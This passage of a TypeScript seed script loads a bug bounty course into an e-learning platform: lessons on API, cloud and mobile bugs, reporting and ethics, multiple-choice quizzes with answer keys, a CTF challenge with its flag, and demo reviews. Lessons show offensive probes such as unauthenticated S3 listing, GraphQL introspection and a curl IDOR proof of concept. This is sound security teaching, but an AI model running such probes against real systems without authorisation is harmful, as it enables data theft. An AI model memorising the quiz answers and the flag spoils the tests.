      const qBB = addLesson({ moduleId: mBB3.id, courseId: cBB.id, title: "Module Quiz: Web Vulnerability Hunting", type: "quiz", videoUrl: "", content: "Test your understanding of access control, injection and logic bugs.", duration: 15 });
      const quizBB1 = createQuiz({ lessonId: qBB.id, courseId: cBB.id, title: "Web Vulnerability Hunting Quiz", description: "Access control, injection and business logic.", passingScore: 70, maxAttempts: 0, shuffleQuestions: true, timeLimit: 15, isFinalExam: false });
      createQuestion({ quizId: quizBB1.id, text: "An attacker changes /api/invoices/1001 to /api/invoices/1002 and sees another customer's invoice. What class of bug is this?", type: "mcq", options: ["Cross-Site Scripting (XSS)", "IDOR / Broken Access Control", "SQL Injection", "Server-Side Request Forgery"], correctAnswer: "IDOR / Broken Access Control", explanation: "Accessing an object by its identifier without an ownership check is an IDOR, the most common form of Broken Access Control.", points: 1 });
      createQuestion({ quizId: quizBB1.id, text: "Which bug lets the server make an outbound request to an attacker-controlled URL, potentially reaching cloud metadata?", type: "mcq", options: ["SSTI", "CSRF", "SSRF", "XSS"], correctAnswer: "SSRF", explanation: "Server-Side Request Forgery tricks the server into fetching internal resources such as 169.254.169.254 cloud metadata.", points: 1 });
      createQuestion({ quizId: quizBB1.id, text: "Redeeming the same gift code twice by firing 20 parallel requests is an example of a:", type: "mcq", options: ["Race condition", "Stored XSS", "Clickjacking", "Open redirect"], correctAnswer: "Race condition", explanation: "Parallel requests processed simultaneously can bypass single-use limits - a classic race condition.", points: 1 });
      createQuestion({ quizId: quizBB1.id, text: "Adding \"role\":\"admin\" into a profile-update request is known as:", type: "mcq", options: ["Mass assignment", "Parameter pollution", "SQL injection", "CORS misconfig"], correctAnswer: "Mass assignment", explanation: "Mass assignment binds client-controlled fields to server-side objects, letting you set fields you should not.", points: 1 });
      createQuestion({ quizId: quizBB1.id, text: "Which XSS type is usually the highest impact?", type: "mcq", options: ["Reflected", "Stored", "DOM-based", "Self-XSS"], correctAnswer: "Stored", explanation: "Stored XSS persists and executes for other users - especially dangerous when viewed by admins.", points: 1 });

      // ===== Module 4 — API & Modern App Hacking =====
      const mBB4 = createModule(cBB.id, "API & Modern Application Hacking");
      addLesson({ moduleId: mBB4.id, courseId: cBB.id, title: "REST & GraphQL API Bugs", type: "text", videoUrl: "", content: "# APIs Are Where the Bugs Are\n\nModern apps = thin UI + rich API. APIs are often older, less tested and less rate-limited.\n\n## Recon\n- Find the spec: `/swagger`, `/openapi.json`, `/api-docs`, `/graphql`.\n- Map endpoints from JS bundles (`katana`, browser devtools).\n\n## BOLA / IDOR in APIs\nObject-level authorisation bugs: change the ID in `/v2/users/{id}`.\n\n## BFLA (Broken Function Level Authorisation)\nCall an admin endpoint as a normal user: `DELETE /admin/users/5`.\n\n## GraphQL specifics\n- **Introspection** open? `{__schema{types{name}}}`\n- **Aliasing** to bypass rate limits.\n- **Mass assignment** via mutations.\n- **IDOR** via `node(id:)`.\n\n> Swap your token with a low-privilege one for every request. Authorisation is the #1 API bug.", duration: 40 });
      addLesson({ moduleId: mBB4.id, courseId: cBB.id, title: "Cloud & Mobile Attack Surface", type: "text", videoUrl: "", content: "# Beyond the Web\n\n## Cloud misconfigurations\n- Public **S3 / GCS / Azure blobs**: `target-backup`, `target-assets`.\n```bash\naws s3 ls s3://target-backup --no-sign-request\n```\n- Leaked **IAM keys** in JS or GitHub - enumerate with `aws sts get-caller-identity`.\n- Subdomain takeover: a dangling CNAME pointing to an unclaimed service.\n\n## Mobile apps\n- Decompile: `apktool d app.apk`, `jadx-gui`, MobSF.\n- Look for **hardcoded API keys**, endpoints and secrets in resources or JS bundles (React Native, Flutter).\n- Test the **backend APIs** the app calls - often weaker than the web.\n\n## IoT / thick clients\n- Inspect update mechanisms, certificates and local APIs.\n\n> Mobile bugs frequently expose backend flaws that web-only hunters never see.", duration: 40 });
      const ctfBB = addLesson({ moduleId: mBB4.id, courseId: cBB.id, title: "CTF: Broken Access Control", type: "ctf", videoUrl: "", content: "Retrieve the private note of user id 1 while authenticated as user id 2. Submit the flag.", duration: 30 });
      createCTFChallenge({ lessonId: ctfBB.id, courseId: cBB.id, title: "Access the Admin Note", description: "You are logged in as a normal user (id 2). The endpoint GET /api/users/{id}/note returns a user's private note. Find the flag stored in the admin's note (id 1).", category: "web", difficulty: "medium", flag: "FLAG{b0la_1s_0w4sp_1}", points: 150, hint: "Swap the numeric id in the request path.", maxAttempts: 10 });

      // ===== Module 5 — From Bug to Impact =====
      const mBB5 = createModule(cBB.id, "From Bug to Impact");
      addLesson({ moduleId: mBB5.id, courseId: cBB.id, title: "Chaining Bugs & Proving Impact", type: "text", videoUrl: "", content: "# One Bug Is Rarely Enough\n\nTriagers pay for **impact**, not cleverness.\n\n## Chaining examples\n- **Self-XSS + CSRF** -> Stored XSS on a victim.\n- **Open redirect + OAuth** -> steal tokens.\n- **IDOR + info leak** -> full account takeover (ATO).\n- **SSRF + cloud metadata** -> IAM keys -> infrastructure takeover.\n\n## Raising severity\nProgress from:\n1. Can I reach it? -> 2. Can I prove it? -> 3. What is the worst case?\n\n## Account Takeover is king\nATO via password reset, OAuth or session bugs is almost always **Critical**.\n\n> Write the impact sentence first: 'An unauthenticated attacker can ... leading to ...'", duration: 35 });
      addLesson({ moduleId: mBB5.id, courseId: cBB.id, title: "Building a Minimal, Non-Destructive PoC", type: "text", videoUrl: "", content: "# The Perfect PoC\n\n## Principles\n- **Minimal** - fewest steps to demonstrate the bug.\n- **Reproducible** - identical result every time.\n- **Non-destructive** - never delete or modify real data; use your own accounts.\n\n## Capture evidence\n1. Exact **HTTP request/response** (Burp 'Copy as curl').\n2. **Screenshots** with the target URL visible.\n3. Short **screen recording** for multi-step chains.\n4. Note **timestamps** and the account identifiers you used.\n\n## Redact responsibly\nBlur other users' PII - never dump real data to make a point.\n\n## Example curl PoC\n```bash\ncurl -H 'Authorization: Bearer <YOUR_TOKEN>' \\\n  'https://api.target.com/v1/users/2/private-notes'\n# returns another user's private notes\n```\n\n> A triager should reproduce your bug in **under 2 minutes**.", duration: 35 });

      // ===== Module 6 — Reporting & Getting Paid =====
      const mBB6 = createModule(cBB.id, "Reporting & Getting Paid");
      addLesson({ moduleId: mBB6.id, courseId: cBB.id, title: "Anatomy of a Winning Report", type: "text", videoUrl: "", content: "# The Report That Gets Paid\n\n## Structure\n1. **Title** - `IDOR in /api/invoices/{id} leaks other customers invoices`\n2. **Severity + CVSS** - justify the score.\n3. **Summary** - 2-3 lines: what, where, impact.\n4. **Steps to reproduce** - numbered, copy-paste ready.\n5. **Proof of concept** - request/response + screenshots.\n6. **Impact** - the business consequence (data breach, ATO, RCE).\n7. **Remediation** - how to fix it.\n\n## Tone\nProfessional and factual, no hype. Do not inflate severity - triagers see through it and it hurts your reputation.\n\n## Template\n```\n## Summary\n## Steps to Reproduce\n1.\n2.\n## Proof of Concept\n## Impact\n## Remediation\n```\n\n> 'Impact' is the section that determines your bounty. Make it undeniable.", duration: 40 });
      addLesson({ moduleId: mBB6.id, courseId: cBB.id, title: "Triage, Duplicates & Disputes", type: "text", videoUrl: "", content: "# Working With Triagers\n\n## The triage flow\nNew -> Triaged -> Needs more info -> Resolved -> Bounty awarded.\n\n## If you get a duplicate\n- Do not argue angrily; ask which report was first.\n- Learn: was it a known endpoint? Improve recon.\n\n## If severity is downgraded\nPolitely explain the **real-world impact** with an extra PoC - not opinion.\n\n## Disputes & mediation\nPlatforms offer mediation. Stay factual, cite the policy and your evidence.\n\n## SLA & responsiveness\nReply quickly to questions; long silences can close your report as 'Informative'.\n\n> Reputation compounds: courteous, precise reporters get invited to **private programs**.", duration: 35 });
      addLesson({ moduleId: mBB6.id, courseId: cBB.id, title: "Building Reputation & Private Programs", type: "text", videoUrl: "", content: "# From Public to Private\n\n## Reputation mechanics\nAccuracy, responsiveness and report quality raise your signal on HackerOne / Bugcrowd. High signal earns **private invites** (less competition, faster payouts).\n\n## Private programs\nInvite-only, smaller scopes, tests at your pace, often higher bounties.\n\n## Specialise to stand out\n- **Web / API** - highest volume.\n- **Mobile** - fewer hunters.\n- **Cloud (AWS/Azure/GCP)** - scarce, high pay.\n- **Crypto / Blockchain** - very high bounties, niche skills.\n- **Hardware / IoT** - rare, prestigious.\n\n## Daily routine of a top hunter\n1. Recon automation runs overnight.\n2. Review new assets and news (a new feature = a new bug).\n3. Manual testing on the juicy 20%.\n4. Write reports; follow up on open tickets.\n\n> Consistent, focused hunting beats sporadic marathon sessions.", duration: 35 });

      // ===== Module 7 — Ethics, Legal & Career =====
      const mBB7 = createModule(cBB.id, "Ethics, Legal & Career");
      addLesson({ moduleId: mBB7.id, courseId: cBB.id, title: "Responsible Disclosure & Staying Legal", type: "text", videoUrl: "", content: "# Ethics Is Your Career\n\n## Disclosure models\n- **Coordinated disclosure** - report privately, vendor fixes, then you may publish.\n- **Full disclosure** - publish immediately (risky, can be unethical).\n- **CVD** - Coordinated Vulnerability Disclosure, the industry norm.\n\n## Never\n- Access or copy real user data.\n- Demand payment ('bug bounty extortion' is extortion - a crime).\n- Test out-of-scope or third-party systems.\n- Publicly dump a vuln before it is fixed.\n\n## Laws to know\n- US CFAA - UK CMA - **Ethiopia Computer Crime Proclamation 958/2016** - EU GDPR.\n\n## Your reputation = your licence\nVendors ban hunters who break rules. A clean record opens doors.\n\n> Ask yourself: 'Would I be comfortable explaining this to my mother and my lawyer?'", duration: 30 });
      addLesson({ moduleId: mBB7.id, courseId: cBB.id, title: "Turning Bounties into a Career", type: "text", videoUrl: "", content: "# Bug Bounty as a Launchpad\n\n## Transferable skills\nRecon, web/API testing and reporting map straight to roles as:\n- Penetration tester\n- Application security engineer\n- Red teamer\n- SOC / vulnerability analyst\n\n## Portfolio\n- Link your **accepted reports** and **Hall of Fame** entries.\n- Certifications strengthen the resume: **OSCP, eJPT, Burp Suite Certified**.\n\n## Ethiopia & Africa\n- Local programs are emerging: banks, telcos, fintech and government VDPs.\n- Platforms are global - you can earn from anywhere with a laptop and internet.\n\n## A 6-month plan\n1. **Month 1-2:** methodology + recon fundamentals.\n2. **Month 3-4:** hunt VDPs (no bounty, faster triage, great practice).\n3. **Month 5+:** paid programs; specialise.\n\n> Start legal, stay curious, document everything. The first valid bug changes everything.", duration: 30 });

      // ===== Final Exam =====
      const examBB = createQuiz({ lessonId: null, courseId: cBB.id, title: "Final Exam: Bug Bounty Hunting", description: "Comprehensive assessment covering recon, web/API bugs, impact, reporting and ethics.", passingScore: 70, maxAttempts: 0, shuffleQuestions: true, timeLimit: 30, isFinalExam: true });
      createQuestion({ quizId: examBB.id, text: "What is the single most important precondition before testing any target?", type: "mcq", options: ["A fast laptop", "A paid Burp Suite licence", "Written authorisation and an in-scope asset", "A VPN"], correctAnswer: "Written authorisation and an in-scope asset", explanation: "Authorisation is everything. Testing out of scope is illegal even with good intentions.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "Which recon technique never sends traffic to the target?", type: "mcq", options: ["Port scanning with nmap", "Passive recon such as crt.sh and Shodan", "Directory fuzzing with ffuf", "Nuclei scanning"], correctAnswer: "Passive recon such as crt.sh and Shodan", explanation: "Passive recon uses third-party data sources and never touches the target.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "Another researcher reported the same root cause before you. Your report is labelled:", type: "mcq", options: ["Critical", "A duplicate", "Informative", "N/A"], correctAnswer: "A duplicate", explanation: "Duplicates generally receive no bounty - speed and recon quality matter.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "Which of these is the strongest sign of a Critical-severity finding?", type: "mcq", options: ["Missing security headers", "Account takeover or RCE", "A cookie without the HttpOnly flag", "Verbose error messages"], correctAnswer: "Account takeover or RCE", explanation: "ATO and RCE have the highest impact and are usually rated Critical.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "In GraphQL, calling node(id:) with another user's id to read their data is a form of:", type: "mcq", options: ["SSTI", "IDOR / BOLA", "CSRF", "Clickjacking"], correctAnswer: "IDOR / BOLA", explanation: "Broken Object Level Authorisation - the GraphQL flavour of IDOR.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "A public S3 bucket containing backups is best classified as:", type: "mcq", options: ["A cloud misconfiguration", "A race condition", "Stored XSS", "An open redirect"], correctAnswer: "A cloud misconfiguration", explanation: "Exposed storage is a cloud misconfiguration, often rated High to Critical depending on data.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "Which section of a report most influences the bounty amount?", type: "mcq", options: ["Your biography", "The Impact section", "The list of tools used", "The screenshot count"], correctAnswer: "The Impact section", explanation: "Impact - what an attacker can actually achieve - drives severity and payout.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "A PoC should always be:", type: "mcq", options: ["Destructive to prove a point", "Minimal, reproducible and non-destructive", "As complex as possible", "Kept secret from the vendor"], correctAnswer: "Minimal, reproducible and non-destructive", explanation: "Clean, safe PoCs get triaged fast and protect your reputation.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "An attacker turns an open redirect plus an OAuth flaw into stolen tokens. This is an example of:", type: "mcq", options: ["Chaining bugs to raise impact", "A false positive", "A duplicate", "Downgrading severity"], correctAnswer: "Chaining bugs to raise impact", explanation: "Chaining low/medium bugs into a high-impact scenario is how hunters maximise bounties.", points: 1 });
      createQuestion({ quizId: examBB.id, text: "Which action would most likely get you banned from a bug bounty platform?", type: "mcq", options: ["Reporting a valid XSS", "Accessing real user data to prove impact", "Asking a triager a clarifying question", "Specialising in mobile testing"], correctAnswer: "Accessing real user data to prove impact", explanation: "Never access or exfiltrate real user data - it violates policy and often the law.", points: 1 });

    } // end bug bounty course guard

  // Add demo student and reviews (only if not already present)
  if (!readDB().users.some(u => u.id === "demo-student-1")) {
    // Resolve course IDs by slug — safe across all if-guards
    const slugToId: Record<string, string> = {};
    for (const slug of [
      "it-support-fundamentals", "ethical-hacking-basics",
      "networking-fundamentals", "database-administration-starter",
      "cyber-security-essentials", "introduction-to-artificial-intelligence",
    ]) {
      const course = getCourseBySlug(slug);
      if (course) slugToId[slug] = course.id;
    }
    const itSupportId = slugToId["it-support-fundamentals"] || "";
    const hackingId = slugToId["ethical-hacking-basics"] || "";
    const networkingId = slugToId["networking-fundamentals"] || "";
    const aiId = slugToId["introduction-to-artificial-intelligence"] || "";

    // 4. Demo reviews
    mutate((d) => {
      const studentId = "demo-student-1";
      d.users.push({
        id: studentId, name: "Sarah Kimani", email: "sarah@example.com",
        passwordHash: bcrypt.hashSync("demo", 10), role: "student" as const,
        bio: "", avatar: "", title: "", createdAt: nowISO(),
      });
      d.reviews.push(
        { id: uid(), courseId: itSupportId, userId: studentId, rating: 5, comment: "Excellent course! Very clear explanations and practical examples. Perfect for beginners.", createdAt: nowISO() },
        { id: uid(), courseId: hackingId, userId: studentId, rating: 5, comment: "Loved the hands-on approach. The instructor explains complex topics in a way that's easy to understand.", createdAt: nowISO() },
        { id: uid(), courseId: networkingId, userId: studentId, rating: 4, comment: "Great introduction to networking. Would love to see more advanced content in a follow-up course.", createdAt: nowISO() },
        { id: uid(), courseId: aiId, userId: studentId, rating: 5, comment: "Brilliant introduction to AI! The workflow lesson made machine learning finally click for me. Highly recommend.", createdAt: nowISO() },
      );
    });

  } // end demo student guard

  // Enterprise tier seed — organizations / knowledge base / security findings
  ensureEnterpriseSeed();

  console.log("[autoseed] Done! " + readDB().courses.length + " courses, 7 categories, reviews created.");
  } catch (err) {
    console.error("[autoseed] Error during seeding (non-fatal):", err);
  }
}
